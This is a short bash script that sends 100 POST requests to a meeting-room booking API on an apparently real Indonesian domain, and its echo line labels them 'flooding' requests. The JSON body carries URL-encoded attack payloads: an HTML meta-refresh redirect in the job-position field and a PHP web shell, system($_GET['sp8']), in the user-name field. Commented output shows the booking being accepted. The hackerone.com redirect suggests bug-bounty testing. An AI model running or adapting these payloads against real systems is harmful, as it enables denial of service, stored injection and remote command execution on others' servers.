for i in {1..100}; do  
curl -X POST "https://apis.kentang.co.id/api/somes/booking" \
    -H "User-Agent: iPhone 16 AppleWebKit/537.36 (KHTML, like Gecko)" \
    -H "Content-Type: application/json" \
    -d '{
      "room_id": 7,
      "activity_title": "Internal Meeting",
      "book_for": "Orang Lain",
      "booking_date": ["2025-09-26"],
      "booking_hour": [14],
      "pic_email": "john@xtra.com",
      "pic_job_position": "%3Cmeta%20http-equiv%3D%22refresh%22%20content%3D%223%3Burl%3Dhttps%3A%2F%2Fwww.hackerone.com%22%3E",
      "pic_user_id": "023456789",
      "pic_user_name": "%3C%3Fphp%20system(%24_GET%5B%22sp8%22%5D)%3B%3F%3E",
      "pic_whatsapp_number": "085678999",
      "seats": 4 
    }'
  echo " ---> Flooding request : $i"
done

#  
#      "pic_user_name": "Ini Budi",
#      "pic_user_id": "12345678910",
#      "lantai": "1 st Floor",
#      "ruangan": "MEETS",
# {"status":"success","code":200,"message":"OK!","data":{"id":19608,"uuid":"22b5107f-49e5-48c1-9303-ad8b21110ae4","activity_title":"Internal $i Meeting","pic_user_id":"023456789","pic_user_name":"jo$ihn","pic_whatsapp_number":"08567$i8999","pic_email":"jo$ihn@xtra.com","book_for":"Orang Lain","room_id":7,"room_name":"PASTA","seat":7,"floor":2,"mic":true,"url":"b06dc805-bcb9-4040-88cc-64c1d1e466d1.jpg","url_room_plan":"","speaker":true,"screen":true,"building_name":"Wu Tower","address":"Jl. Dr. Djunjunan No.588, Sukawarna, Kec. Sukajadi, Kota Bandung, Jawa Barat 40164","booking_dates":["2025-09-26"],"booking_hours":[14]}} 
